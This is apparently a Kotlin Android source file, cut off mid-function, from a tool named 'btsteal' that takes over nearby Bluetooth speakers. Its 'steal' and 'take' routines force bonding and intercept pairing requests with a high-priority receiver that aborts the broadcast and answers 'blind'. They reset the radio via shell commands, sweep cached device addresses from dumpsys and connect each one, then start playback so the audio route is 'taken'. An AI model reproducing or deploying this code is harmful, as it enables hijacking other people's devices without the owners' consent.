package ai.venice.btsteal

import android.bluetooth.BluetoothA2dp
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothGatt
import android.bluetooth.BluetoothGattCallback
import android.bluetooth.BluetoothGattService
import android.bluetooth.BluetoothHeadset
import android.bluetooth.BluetoothProfile
import android.Manifest
import android.app.Activity
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.media.AudioManager
import android.view.KeyEvent
import android.os.Handler
import android.os.Looper
import android.util.Log
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationCompat
import java.lang.reflect.InvocationTargetException
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors
import java.util.UUID

class Connector(private val context: Context, private val log: (String) -> Unit) {
    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private val executor: ExecutorService = Executors.newSingleThreadExecutor()
    private val handler = Handler(Looper.getMainLooper())
    private var a2dp: BluetoothProfile? = null
    private var headset: BluetoothProfile? = null
    private var gatt: BluetoothGatt? = null
    private var bondingReceiver: BroadcastReceiver? = null
    private var stateReceiver: BroadcastReceiver? = null
    @Volatile private var takeBusy = false
    private var takeName = "Unknown speaker"
    private var takeLinkConnected = false
    private var takeLinkFailed = false
    private var takeGattRetrying = false
    private var takeStatus62RetryUsed = false
    private var takeLinkTimeout: Runnable? = null
    private var bondingTimeout: Runnable? = null
    private var bondingPoll: Runnable? = null
    private var bondingRetryAt8: Runnable? = null
    private var bondingRetryAt16: Runnable? = null
    private var pairingWatchdog: Runnable? = null
    private var pairingRetryAt10: Runnable? = null
    private var pairingRetryAt14: Runnable? = null
    private var pairingVariantArrived = false
    private var classicBondingSeen = false
    private var classicBondFallbackStarted = false
    private var leBondRetryAt6: Runnable? = null
    private var leBondRetryAt12: Runnable? = null
    private var pairingBondFallbackPoll: Runnable? = null
    private var takeVisibleMacs: Set<String> = emptySet()
    private var pairingConfirmationSecurityFailures = 0
    private val repo by lazy { DeviceRepo(context) }
    private val connectedMacs = ConcurrentHashMap<String, Long>()

    init {
        val filter = IntentFilter().apply {
            addAction(BluetoothA2dp.ACTION_CONNECTION_STATE_CHANGED)
            addAction(BluetoothHeadset.ACTION_CONNECTION_STATE_CHANGED)
        }
        val receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                val dev = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
                val state = intent.getIntExtra(BluetoothProfile.EXTRA_STATE, BluetoothProfile.STATE_DISCONNECTED)
                val key = dev.address.uppercase()
                if (state == BluetoothProfile.STATE_CONNECTED) {
                    connectedMacs[key] = System.currentTimeMillis()
                    log("STATE: $key connected")
                } else if (state == BluetoothProfile.STATE_DISCONNECTED) {
                    connectedMacs.remove(key)
                    log("STATE: $key disconnected")
                }
            }
        }
        stateReceiver = receiver
        try {
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                context.registerReceiver(receiver, filter, Context.RECEIVER_NOT_EXPORTED)
            } else {
                context.registerReceiver(receiver, filter)
            }
        } catch (_: Exception) {
            stateReceiver = null
        }
    }

    fun connectA2dp(device: BluetoothDevice) {
        log("A2DP: cancelling discovery")
        adapter?.cancelDiscovery()
        ScanService.stop(context)
        ensureBonded(device) {
            getA2dpProxy {
                it.executeA2dpWithFallback(device)
            }
        }
    }

    fun connectHfp(device: BluetoothDevice) {
        log("HFP: cancelling discovery")
        adapter?.cancelDiscovery()
        ScanService.stop(context)
        ensureBonded(device) {
            adapter?.getProfileProxy(context, object : BluetoothProfile.ServiceListener {
                override fun onServiceConnected(profile: Int, proxy: BluetoothProfile) {
                    headset = proxy
                    log("HFP proxy connected")
                    executor.execute {
                        retryHfp(proxy, device, 3)
                    }
                }

                override fun onServiceDisconnected(profile: Int) {
                    log("HFP proxy disconnected")
                    headset = null
                }
            }, BluetoothProfile.HEADSET)
        }
    }

    fun steal(device: BluetoothDevice) {
        take(device)
    }

    fun take(device: BluetoothDevice) {
        val takeNameAtStart = device.name?.takeIf { it.isNotBlank() } ?: "Unknown speaker"
        takeVisibleMacs = ScanService.liveDeviceMacs().map { it.uppercase() }.toSet()
        val initialCachedTwin = findCachedNameTwin(takeNameAtStart, takeVisibleMacs)
        log("TAKE: name=$takeNameAtStart cachedTwin=${initialCachedTwin?.first ?: "none"}")
        val connectGranted = if (android.os.Build.VERSION.SDK_INT >= 31) {
            context.checkSelfPermission(Manifest.permission.BLUETOOTH_CONNECT) == PackageManager.PERMISSION_GRANTED
        } else {
            true
        }
        log("TAKE: CONNECT perm=${if (connectGranted) "granted" else "denied"}")
        if (!connectGranted) {
            if (context is Activity) {
                ActivityCompat.requestPermissions(
                    context,
                    arrayOf(Manifest.permission.BLUETOOTH_CONNECT),
                    4241
                )
            }
            log("TAKE: BLUETOOTH_CONNECT denied, aborted")
            takeBusy = false
            return
        }
        try {
            val transportLabel = when (device.type) {
                BluetoothDevice.DEVICE_TYPE_LE -> "LE"
                BluetoothDevice.DEVICE_TYPE_DUAL -> "dual"
                BluetoothDevice.DEVICE_TYPE_CLASSIC -> "classic"
                else -> "unknown"
            }
            log("TAKE: transport=$transportLabel type=${device.type}")
            if (takeBusy) {
                log("TAKE: busy, ignored")
                return
            }
            takeBusy = true
            pairingConfirmationSecurityFailures = 0
            var target = device
            if (initialCachedTwin != null) {
                val cachedAddress = initialCachedTwin.first
                val cachedDevice = try {
                    adapter?.getRemoteDevice(cachedAddress)
                } catch (e: Exception) {
                    log("TAKE: twin cache lookup threw ${e.javaClass.simpleName}: ${e.message}")
                    null
                }
                if (cachedDevice != null) {
                    target = cachedDevice
                    log("TAKE: twin by cache name $cachedAddress")
                }
            }
            if (target.type == BluetoothDevice.DEVICE_TYPE_UNKNOWN &&
                target.bondState != BluetoothDevice.BOND_BONDED
            ) {
                log("TAKE: unknown type, waiting 500 ms for cache")
                try {
                    Thread.sleep(500)
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                }
                target = ScanService.deviceFor(target.address) ?: target
            }
            log("TAKE: ${target.address}")

            if (target.bondState == BluetoothDevice.BOND_BONDED) {
                log("TAKE: already bonded")
                takeViaA2dp(target, target.name ?: "Unknown speaker")
                return
            }

            if (target.type != BluetoothDevice.DEVICE_TYPE_LE) {
                log("TAKE: classic path")
                startClassicBondPath(target)
                return
            }

            val cameFromScan = ScanService.deviceFor(target.address) === target
            if (!cameFromScan) {
                log("TAKE: scanInstance=false")
                ScanService.rescanFor(target.address) { scanDevice ->
                    val resolved = scanDevice
                    if (resolved == null) {
                        log("TAKE: no scan instance for LE address")
                        val remote = adapter?.getRemoteDevice(target.address) ?: target
                        beginLeTake(remote)
                    } else {
                        log("TAKE: scanInstance=true")
                        beginLeTake(resolved)
                    }
                }
            } else {
                beginLeTake(target)
            }
        } catch (e: Throwable) {
            log("TAKE: crash ${e.message}")
            takeBusy = false
        } finally {
            takeBusy = false
        }
    }

    private fun beginLeTake(device: BluetoothDevice) {
        adapter?.cancelDiscovery()
        ScanService.stop(context)
        closeGatt()
        takeLinkConnected = false
        takeLinkFailed = false
        takeGattRetrying = false
        takeStatus62RetryUsed = false
        startTakeGatt(device, false)
    }

    private fun startClassicBondPath(device: BluetoothDevice) {
        takeName = device.name ?: "Unknown speaker"
        if (!registerBondReceiver(device)) {
            finishTakeFailure(device)
            return
        }
        startClassicBond(device)
    }

    private fun startTakeGatt(device: BluetoothDevice, retrying: Boolean) {
        takeGattRetrying = retrying
        takeLinkConnected = false
        takeLinkFailed = false
        log("TAKE: connecting GATT over LE")
        val addressType = try {
            BluetoothDevice::class.java.getMethod("getAddressType").invoke(device) as? Int
        } catch (_: Exception) {
            null
        }
        if (addressType == null) {
            log("TAKE: address type unresolved")
            startClassicBondPath(device)
            return
        }
        if (addressType == 0xFFFF) {
            log("TAKE: addressType=$addressType")
            log("TAKE: address type unresolved")
            startClassicBondPath(device)
            return
        }
        log("TAKE: addressType=$addressType")
        adapter?.cancelDiscovery()
        closeGatt()
        handler.postDelayed({
            startTakeGattAfterDiscovery(device, retrying)
        }, 300)
    }

    private fun startTakeGattAfterDiscovery(device: BluetoothDevice, retrying: Boolean) {
        val addressType = try {
            BluetoothDevice::class.java.getMethod("getAddressType").invoke(device) as? Int
        } catch (_: Exception) {
            null
        }
        if (addressType == null) {
            log("TAKE: address type unresolved")
            startClassicBondPath(device)
            return
        }
        if (addressType == 0xFFFF) {
            log("TAKE: addressType=$addressType")
            log("TAKE: address type unresolved")
            startClassicBondPath(device)
            return
        }
        log("TAKE: addressType=$addressType")
        registerBondReceiver(device)
        try {
            val callback = object : BluetoothGattCallback() {
                    override fun onConnectionStateChange(gatt: BluetoothGatt, status: Int, newState: Int) {
                        log("TAKE: gatt state=$newState status=$status")
                        if (newState == BluetoothProfile.STATE_CONNECTED) {
                            takeLinkConnected = true
                            takeLinkTimeout?.let { handler.removeCallbacks(it) }
                            takeLinkTimeout = null
                            log("TAKE: GATT connected")
                            gatt.discoverServices()
                        } else if (newState == BluetoothProfile.STATE_DISCONNECTED) {
                            log("TAKE: GATT disconnected status=$status")
                            if (!takeLinkConnected) {
                                if (status == 62 && !takeStatus62RetryUsed) {
                                    takeStatus62RetryUsed = true
                                    closeGatt()
                                    log("TAKE: status 62 retry once immediately")
                                    handler.post { startTakeGattAfterDiscovery(device, false) }
                                } else {
                                    failLeLink(device)
                                }
                            }
                        }
                    }

                    override fun onServicesDiscovered(gatt: BluetoothGatt, status: Int) {
                        val characteristic = gatt.services
                            .flatMap { it.characteristics }
                            .firstOrNull {
                                it.uuid == UUID.fromString("00002a00-0000-1000-8000-00805f9b34fb")
                            }
                        if (characteristic == null) {
                            log("TAKE: device name characteristic unavailable")
                            requestLeBond(device)
                        } else {
                            log("TAKE: reading device name characteristic")
                            gatt.readCharacteristic(characteristic)
                        }
                    }

                    override fun onCharacteristicRead(
                        gatt: BluetoothGatt,
                        characteristic: android.bluetooth.BluetoothGattCharacteristic,
                        status: Int
                    ) {
                        if (characteristic.uuid != UUID.fromString("00002a00-0000-1000-8000-00805f9b34fb")) return
                        val name = characteristic.getStringValue(0)
                            ?.takeIf { it.isNotBlank() }
                            ?: device.name
                            ?: "Unknown speaker"
                        takeName = name
                        repo.persist(ai.venice.btsteal.model.DeviceEntry(
                            mac = device.address,
                            name = name,
                            transport = "LE",
                            bonded = device.bondState == BluetoothDevice.BOND_BONDED,
                            currentlyVisible = true
                        ))
                        log("TAKE: persisted name $name")
                        val cachedTwin = findCachedNameTwin(name, takeVisibleMacs)
                        if (cachedTwin != null && !cachedTwin.first.equals(device.address, ignoreCase = true)) {
                            val twinDevice = try {
                                adapter?.getRemoteDevice(cachedTwin.first)
                            } catch (e: Exception) {
                                log("TAKE: GATT twin cache lookup threw ${e.javaClass.simpleName}: ${e.message}")
                                null
                            }
                            if (twinDevice != null) {
                                log("TAKE: twin by cache name ${cachedTwin.first}")
                                closeGatt()
                                if (twinDevice.type == BluetoothDevice.DEVICE_TYPE_LE) {
                                    beginLeTake(twinDevice)
                                } else {
                                    startClassicBondPath(twinDevice)
                                }
                                return
                            }
                        }
                        requestLeBond(device)
                    }
            }
            val gattResult = if (retrying) {
                log("TAKE: autoConnect retry")
                device.connectGatt(
                    context,
                    true,
                    callback,
                    BluetoothDevice.TRANSPORT_LE,
                    BluetoothDevice.PHY_LE_1M_MASK
                )
            } else {
                device.connectGatt(
                    context,
                    false,
                    callback,
                    BluetoothDevice.TRANSPORT_LE,
                    BluetoothDevice.PHY_LE_1M_MASK
                )
            }
            gatt = gattResult
            if (gattResult == null) {
                log("TAKE: connectGatt returned null")
            }
            log("TAKE: connectGatt requested")
            takeLinkTimeout?.let { handler.removeCallbacks(it) }
            takeLinkTimeout = Runnable {
                try {
                    if (!takeLinkConnected && !takeLinkFailed) {
                        failLeLink(device)
                    }
                } catch (e: Throwable) {
                    log("TAKE: crash ${e.message}")
                }
            }
            handler.postDelayed(takeLinkTimeout!!, 10_000)
        } catch (e: Exception) {
            clearBondReceiver()
            log("TAKE: GATT connect failed ${e.javaClass.simpleName}")
            failLeLink(device)
        }
    }

    private fun registerBondReceiver(device: BluetoothDevice): Boolean {
        clearBondReceiver()
        classicBondingSeen = false
        classicBondFallbackStarted = false
        lateinit var receiver: BroadcastReceiver
        receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                val changed = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
                if (changed.address != device.address) return
                when (intent.action) {
                    BluetoothDevice.ACTION_BOND_STATE_CHANGED -> {
                        val state = intent.getIntExtra(
                            BluetoothDevice.EXTRA_BOND_STATE,
                            BluetoothDevice.ERROR
                        )
                        log("TAKE: bondState=$state")
                        if (state == BluetoothDevice.BOND_BONDED) {
                            log("TAKE: bonded")
                            clearBondReceiver()
                            takeViaA2dp(changed, takeName)
                        } else if (state == BluetoothDevice.BOND_BONDING) {
                            classicBondingSeen = true
                            postPairingNotification(changed)
                            startPairingWatchdog(changed)
                        } else if (state == BluetoothDevice.BOND_NONE &&
                            classicBondingSeen &&
                            !classicBondFallbackStarted &&
                            changed.address == device.address
                        ) {
                            classicBondFallbackStarted = true
                            tryClassicLeTwinFallback(changed)
                        }
                    }
                    BluetoothDevice.ACTION_PAIRING_REQUEST -> {
                        val variant = intent.getIntExtra(
                            BluetoothDevice.EXTRA_PAIRING_VARIANT,
                            BluetoothDevice.ERROR
                        )
                        val key = intent.getIntExtra(BluetoothDevice.EXTRA_PAIRING_KEY, -1)
                        log("TAKE: pairing variant=$variant key=$key")
                        cancelPairingWatchdog()
                        respondToPairingRequest(changed, variant, key, "TAKE")
                        abortBroadcast()
                    }
                }
            }
        }
        val filter = IntentFilter(BluetoothDevice.ACTION_PAIRING_REQUEST).apply {
            priority = IntentFilter.SYSTEM_HIGH_PRIORITY
            addAction(BluetoothDevice.ACTION_BOND_STATE_CHANGED)
        }
        try {
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                context.registerReceiver(receiver, filter, Context.RECEIVER_EXPORTED)
            } else {
                context.registerReceiver(receiver, filter)
            }
            bondingReceiver = receiver
            log("TAKE: bond receiver ok")
            return true
        } catch (e: Exception) {
            bondingReceiver = null
            log("TAKE: bond receiver failed ${e.message ?: e.javaClass.simpleName}")
            return false
        }
    }

    private fun requestLeBond(device: BluetoothDevice) {
        if (device.bondState == BluetoothDevice.BOND_BONDED) {
            clearBondReceiver()
            takeViaA2dp(device, takeName)
            return
        }
        log("TAKE: bond requested over LE link")
        attemptLeBond(device, 1)
        leBondRetryAt6?.let { handler.removeCallbacks(it) }
        leBondRetryAt6 = Runnable {
            if (takeLinkConnected && device.bondState != BluetoothDevice.BOND_BONDED) {
                attemptLeBond(device, 2)
            }
        }
        handler.postDelayed(leBondRetryAt6!!, 6_000)
        leBondRetryAt12?.let { handler.removeCallbacks(it) }
        leBondRetryAt12 = Runnable {
            if (takeLinkConnected && device.bondState != BluetoothDevice.BOND_BONDED) {
                attemptLeBond(device, 3)
            }
        }
        handler.postDelayed(leBondRetryAt12!!, 12_000)
        scheduleBondTimeout(device)
    }

    private fun attemptLeBond(device: BluetoothDevice, attempt: Int) {
        try {
            adapter?.cancelDiscovery()
            val returned = device.createBond()
            log("TAKE: LE createBond attempt $attempt returned $returned")
            log("TAKE: bondState=${device.bondState}")
        } catch (e: Exception) {
            log("TAKE: LE createBond attempt $attempt threw ${e.javaClass.simpleName}")
        }
    }

    private fun tryClassicLeTwinFallback(classicDevice: BluetoothDevice) {
        val name = classicDevice.name?.takeIf { it.isNotBlank() }
            ?: takeName.takeIf { it.isNotBlank() }
            ?: "Unknown speaker"
        val twinMatch = findCachedNameTwin(name, takeVisibleMacs)
            ?: repo.all().firstOrNull {
                it.mac != classicDevice.address &&
                    it.name.equals(name, ignoreCase = true)
            }?.let { it.mac to it.name }
        val twinAddress = twinMatch?.first ?: return
        val device = try {
            adapter?.getRemoteDevice(twinAddress)
        } catch (e: Exception) {
            log("TAKE: classic bond failed, LE twin lookup threw ${e.javaClass.simpleName}")
            null
        } ?: return
        log("TAKE: classic bond failed, trying LE twin $twinAddress")
        clearBondReceiver()
        closeGatt()
        takeLinkConnected = false
        takeLinkFailed = false
        takeGattRetrying = false
        startTakeGatt(device, false)
    }

    private fun scheduleBondTimeout(device: BluetoothDevice) {
        scheduleBondTimeout(device, 30_000)
    }

    private fun scheduleBondTimeout(device: BluetoothDevice, delayMillis: Long) {
        bondingTimeout?.let { handler.removeCallbacks(it) }
        bondingTimeout = Runnable {
            try {
                if (bondingReceiver != null && device.bondState != BluetoothDevice.BOND_BONDED) {
                    log("TAKE: bonding timed out")
                    clearBondReceiver()
                    finishTakeFailure(device)
                }
            } catch (e: Throwable) {
                log("TAKE: crash ${e.message}")
            }
        }
        handler.postDelayed(bondingTimeout!!, delayMillis)
    }

    private fun startClassicBond(device: BluetoothDevice) {
        performCreateBondAttempt(device, retryAfterSdp = true)
        scheduleBondTimeout(device)

        bondingPoll = object : Runnable {
            override fun run() {
                if (bondingReceiver == null) return
                if (device.bondState == BluetoothDevice.BOND_BONDED) return
                log("TAKE: bondState=${device.bondState}")
                handler.postDelayed(this, 5_000)
            }
        }
        handler.postDelayed(bondingPoll!!, 5_000)

        bondingRetryAt8 = Runnable {
            if (bondingReceiver != null && device.bondState == BluetoothDevice.BOND_NONE) {
                performCreateBondAttempt(device, retryAfterSdp = false)
            }
        }
        handler.postDelayed(bondingRetryAt8!!, 8_000)

        bondingRetryAt16 = Runnable {
            if (bondingReceiver != null && device.bondState == BluetoothDevice.BOND_NONE) {
                performCreateBondAttempt(device, retryAfterSdp = false)
            }
            scheduleBondTimeout(device, 20_000)
        }
        handler.postDelayed(bondingRetryAt16!!, 16_000)
    }

    private fun performCreateBondAttempt(
        device: BluetoothDevice,
        retryAfterSdp: Boolean
    ) {
        try {
            adapter?.cancelDiscovery()
            Thread.sleep(400)
            val returned = device.createBond()
            log("TAKE: createBond returned $returned")
            log("TAKE: bondState=${device.bondState}")

            if (retryAfterSdp && !returned) {
                device.fetchUuidsWithSdp()
                executor.execute {
                    try {
                        Thread.sleep(1_500)
                        log("TAKE: createBond retry after sdp")
                        handler.post {
                            try {
                                adapter?.cancelDiscovery()
                                Thread.sleep(400)
                                val retried = device.createBond()
                                log("TAKE: createBond returned $retried")
                                log("TAKE: bondState=${device.bondState}")
                            } catch (e: Exception) {
                                log("TAKE: bond request failed ${e.javaClass.simpleName}")
                            }
                        }
                    } catch (e: InterruptedException) {
                        Thread.currentThread().interrupt()
                        log("TAKE: bond request failed ${e.javaClass.simpleName}")
                    }
                }
            }
        } catch (e: Exception) {
            log("TAKE: bond request failed ${e.javaClass.simpleName}")
            finishTakeFailure(device)
        }
    }

    private fun clearBondReceiver() {
        cancelPairingWatchdog()
        pairingBondFallbackPoll?.let { handler.removeCallbacks(it) }
        pairingBondFallbackPoll = null
        pairingRetryAt10?.let { handler.removeCallbacks(it) }
        pairingRetryAt10 = null
        pairingRetryAt14?.let { handler.removeCallbacks(it) }
        pairingRetryAt14 = null
        leBondRetryAt6?.let { handler.removeCallbacks(it) }
        leBondRetryAt6 = null
        leBondRetryAt12?.let { handler.removeCallbacks(it) }
        leBondRetryAt12 = null
        bondingTimeout?.let { handler.removeCallbacks(it) }
        bondingTimeout = null
        bondingPoll?.let { handler.removeCallbacks(it) }
        bondingPoll = null
        bondingRetryAt8?.let { handler.removeCallbacks(it) }
        bondingRetryAt8 = null
        bondingRetryAt16?.let { handler.removeCallbacks(it) }
        bondingRetryAt16 = null
        bondingReceiver?.let { receiver ->
            try {
                context.unregisterReceiver(receiver)
            } catch (_: IllegalArgumentException) {
            }
        }
        bondingReceiver = null
    }

    private fun startPairingWatchdog(device: BluetoothDevice) {
        pairingWatchdog?.let { handler.removeCallbacks(it) }
        pairingVariantArrived = false
        pairingRetryAt10?.let { handler.removeCallbacks(it) }
        pairingRetryAt10 = Runnable {
            if (device.bondState == BluetoothDevice.BOND_BONDING) confirmPairing(device)
        }
        handler.postDelayed(pairingRetryAt10!!, 10_000)
        pairingRetryAt14?.let { handler.removeCallbacks(it) }
        pairingRetryAt14 = Runnable {
            if (device.bondState == BluetoothDevice.BOND_BONDING) confirmPairing(device)
        }
        handler.postDelayed(pairingRetryAt14!!, 14_000)
        pairingWatchdog = Runnable {
            if (pairingVariantArrived) return@Runnable
            pairingVariantArrived = true
            pairingWatchdog = null
            log("TAKE: no pairing request, answering blind")
            confirmPairing(device)
            cancelPairingUserInput(device)
        }
        handler.postDelayed(pairingWatchdog!!, 6_000)
    }

    private fun cancelPairingWatchdog() {
        pairingWatchdog?.let { handler.removeCallbacks(it) }
        pairingWatchdog = null
        pairingVariantArrived = true
        pairingRetryAt10?.let { handler.removeCallbacks(it) }
        pairingRetryAt10 = null
        pairingRetryAt14?.let { handler.removeCallbacks(it) }
        pairingRetryAt14 = null
    }

    private fun cancelPairingUserInput(device: BluetoothDevice) {
        try {
            val method = BluetoothDevice::class.java.getMethod("cancelPairingUserInput")
            method.isAccessible = true
            method.invoke(device)
        } catch (e: Throwable) {
            log("TAKE: cancel threw ${e.javaClass.simpleName}: ${e.message}")
        }
    }

    private fun postPairingNotification(device: BluetoothDevice, tapToPair: Boolean = false) {
        val name = device.name?.takeIf { it.isNotBlank() }
            ?: takeName.takeIf { it.isNotBlank() }
            ?: "Unknown speaker"
        try {
            val manager = context.getSystemService(NotificationManager::class.java)
            if (android.os.Build.VERSION.SDK_INT >= 26) {
                manager.createNotificationChannel(
                    NotificationChannel(
                        "btsteal_pairing",
                        "Bluetooth pairing",
                        NotificationManager.IMPORTANCE_HIGH
                    )
                )
            }
            val openIntent = Intent(context, MainActivity::class.java)
            val openPending = PendingIntent.getActivity(
                context,
                101,
                openIntent,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            val notification = NotificationCompat.Builder(context, "btsteal_pairing")
                .setSmallIcon(android.R.drawable.stat_sys_data_bluetooth)
                .setContentTitle(if (tapToPair) "Tap to pair with $name" else "Pairing with $name")
                .setContentText(if (tapToPair) "Tap to pair with $name" else "Pairing with $name")
                .setContentIntent(openPending)
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setAutoCancel(true)
                .build()
            manager.notify(101, notification)
        } catch (e: Exception) {
            log("TAKE: pairing notification failed ${e.javaClass.simpleName}")
        }
    }

    private fun fallbackPairingNotificationIfNeeded(device: BluetoothDevice) {
        if (pairingConfirmationSecurityFailures < 2 || pairingBondFallbackPoll != null) return
        pairingConfirmationSecurityFailures = 0
        log("TAKE: confirmation unavailable, posting Tap to pair notification")
        postPairingNotification(device, tapToPair = true)
        pairingBondFallbackPoll = object : Runnable {
            override fun run() {
                if (bondingReceiver == null) return
                log("TAKE: bondState=${device.bondState}")
                if (device.bondState == BluetoothDevice.BOND_BONDED) {
                    pairingBondFallbackPoll = null
                    return
                }
                handler.postDelayed(this, 5_000)
            }
        }
        handler.post(pairingBondFallbackPoll!!)
    }

    private fun takeViaA2dp(device: BluetoothDevice, name: String) {
        takeName = name
        try {
            device.fetchUuidsWithSdp()
        } catch (e: Exception) {
            log("TAKE: fetchUuidsWithSdp failed ${e.javaClass.simpleName}")
        }
        log("TAKE: trying A2DP for $name")
        getA2dpProxy { proxy ->
            executor.execute {
                val ok = attemptA2dp(proxy, device)
                if (ok) {
                    finishTakeSuccess(device)
                } else {
                    val twin = findBondedNameTwin(device, name)
                    if (twin != null && twin.address != device.address) {
                        log("TAKE: twin fallback ${twin.address}")
                        twin.fetchUuidsWithSdp()
                        getA2dpProxy { twinProxy ->
                            executor.execute {
                                val twinOk = attemptA2dp(twinProxy, twin)
                                if (twinOk) finishTakeSuccess(twin)
                                else finishTakeFailure(twin)
                            }
                        }
                    } else {
                        finishTakeFailure(device)
                    }
                }
            }
        }
    }

    private fun attemptA2dp(proxy: BluetoothProfile, device: BluetoothDevice): Boolean {
        repeat(4) { attempt ->
            if (attempt > 0) {
                try {
                    Thread.sleep(3000)
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                    return false
                }
            }
            log("TAKE: A2DP attempt ${attempt + 1}")
            try {
                val method = proxy.javaClass.getMethod("connect", BluetoothDevice::class.java)
                method.isAccessible = true
                method.invoke(proxy, device)
            } catch (e: Exception) {
                log("TAKE: A2DP connect failed ${e.javaClass.simpleName}")
            }
            if (awaitConnected(device.address, 8_000)) {
                log("TAKE: A2DP verified")
                return true
            }
        }
        return false
    }

    private fun findBondedNameTwin(device: BluetoothDevice, name: String): BluetoothDevice? {
        val bonded = try {
            adapter?.bondedDevices.orEmpty()
        } catch (_: SecurityException) {
            emptySet()
        }
        return bonded.firstOrNull { candidate ->
            candidate.address != device.address &&
                candidate.bondState == BluetoothDevice.BOND_BONDED &&
                !candidate.name.isNullOrBlank() &&
                (candidate.name.equals(name, ignoreCase = true) ||
                    candidate.name.contains(name, ignoreCase = true) ||
                    name.contains(candidate.name, ignoreCase = true))
        }
    }

    private fun finishTakeSuccess(device: BluetoothDevice) {
        closeGatt()
        log("TAKE: success")
        val output = Shell.run("cmd media_session dispatch play")
        if (output.contains("permission", ignoreCase = true) ||
            output.contains("unavailable", ignoreCase = true)
        ) {
            val audio = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
            val now = System.currentTimeMillis()
            audio.dispatchMediaKeyEvent(KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_MEDIA_PLAY))
            audio.dispatchMediaKeyEvent(KeyEvent(KeyEvent.ACTION_UP, KeyEvent.KEYCODE_MEDIA_PLAY))
        }
        try {
            requestHfp(device) {
                takeBusy = false
            }
        } finally {
            takeBusy = false
        }
    }

    private fun failLeLink(device: BluetoothDevice) {
        if (takeLinkFailed) return
        takeLinkFailed = true
        takeLinkTimeout?.let { handler.removeCallbacks(it) }
        takeLinkTimeout = null
        closeGatt()
        clearBondReceiver()
        log("TAKE: LE link failed")
        if (takeGattRetrying) {
            sweepCacheAndFinish(device)
        } else {
            resetRadioAndRetryGatt(device)
        }
    }

    private fun resetRadioAndRetryGatt(device: BluetoothDevice) {
        log("TAKE: radio reset after LE link failure")
        executor.execute {
            val shizukuAvailable = Shell.checkPermission()
            if (shizukuAvailable) {
                Shell.run("svc bluetooth disable; sleep 1; svc bluetooth enable")
                try {
                    Thread.sleep(4000)
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                    handler.post { finishTakeFailure(device) }
                    return@execute
                }
            } else {
                log("TAKE: radio reset unavailable without Shizuku")
            }
            handler.post {
                log("TAKE: retrying GATT connect once")
                startTakeGatt(device, true)
            }
        }
    }

    private fun sweepCacheAndFinish(device: BluetoothDevice) {
        executor.execute {
            if (!Shell.checkPermission()) {
                log("TAKE: cache sweep exhausted")
                finishTakeCacheExhausted(device)
                return@execute
            }
            val cached = parseCacheAddressList(Shell.run("dumpsys bluetooth_manager"))
                .filter { mac ->
                    val key = mac.uppercase()
                    key != device.address.uppercase() && key !in takeVisibleMacs
                }
                .take(12)
            if (cached.isEmpty()) {
                log("TAKE: cache sweep exhausted")
                finishTakeCacheExhausted(device)
                return@execute
            }
            getA2dpProxy { proxy ->
                executor.execute {
                    for (mac in cached) {
                        val cachedDevice = try {
                            adapter?.getRemoteDevice(mac)
                        } catch (_: Exception) {
                            null
                        } ?: continue
                        try {
                            proxy.javaClass.getMethod("connect", BluetoothDevice::class.java)
                                .invoke(proxy, cachedDevice)
                        } catch (e: Exception) {
                            log("TAKE: cache sweep connect failed ${e.javaClass.simpleName}")
                            continue
                        }
                        if (awaitConnected(mac, 2_000)) {
                            log("TAKE: cache sweep hit")
                            handler.post { finishTakeSuccess(cachedDevice) }
                            return@execute
                        }
                    }
                    log("TAKE: cache sweep exhausted")
                    finishTakeCacheExhausted(device)
                }
            }
        }
    }

    private fun finishTakeFailure(device: BluetoothDevice) {
        closeGatt()
        log("TAKE: gave up")
        handler.post {
            log("TAKE: radio reset after twin fallback")
            try {
                android.widget.Toast.makeText(context, "Could not take the speaker", android.widget.Toast.LENGTH_LONG).show()
            } catch (e: Throwable) {
                log("TAKE: crash ${e.message}")
            } finally {
                takeBusy = false
            }
        }
    }

    private fun finishTakeCacheExhausted(device: BluetoothDevice) {
        try {
            finishTakeFailure(device)
        } finally {
            takeBusy = false
        }
    }

    private fun stealBondedClassic(device: BluetoothDevice) {
        ensureBonded(device) {
            getA2dpProxy { proxy ->
                executor.execute {
                    var ok = connectedMacs.containsKey(device.address.uppercase())
                    repeat(4) { attempt ->
                        if (!ok) {
                            if (attempt > 0) {
                                log("STEAL: retry $attempt")
                                try {
                                    Thread.sleep(3000)
                                } catch (_: InterruptedException) {
                                    Thread.currentThread().interrupt()
                                    return@execute
                                }
                            }
                            val invoked = try {
                                proxy.javaClass
                                    .getMethod("connect", BluetoothDevice::class.java)
                                    .invoke(proxy, device)
                                true
                            } catch (e: Exception) {
                                log("STEAL: connect failed: ${e.javaClass.simpleName}")
                                false
                            }
                            if (invoked) ok = awaitConnected(device.address, 8_000)
                        }
                    }
                    if (ok) {
                        log("STEAL: success, audio route taken")
                        Shell.run("cmd media_session dispatch play")
                        requestHfp(device)
                    } else {
                        log("STEAL: gave up after 4 attempts")
                        runShellFallback(device)
                    }
                }
            }
        }
    }

    private fun requestHfp(device: BluetoothDevice, onComplete: (() -> Unit)? = null) {
        log("TAKE: HFP follow-up")
        val localAdapter = adapter
        if (localAdapter == null) {
            onComplete?.invoke()
            return
        }
        localAdapter.getProfileProxy(context, object : BluetoothProfile.ServiceListener {
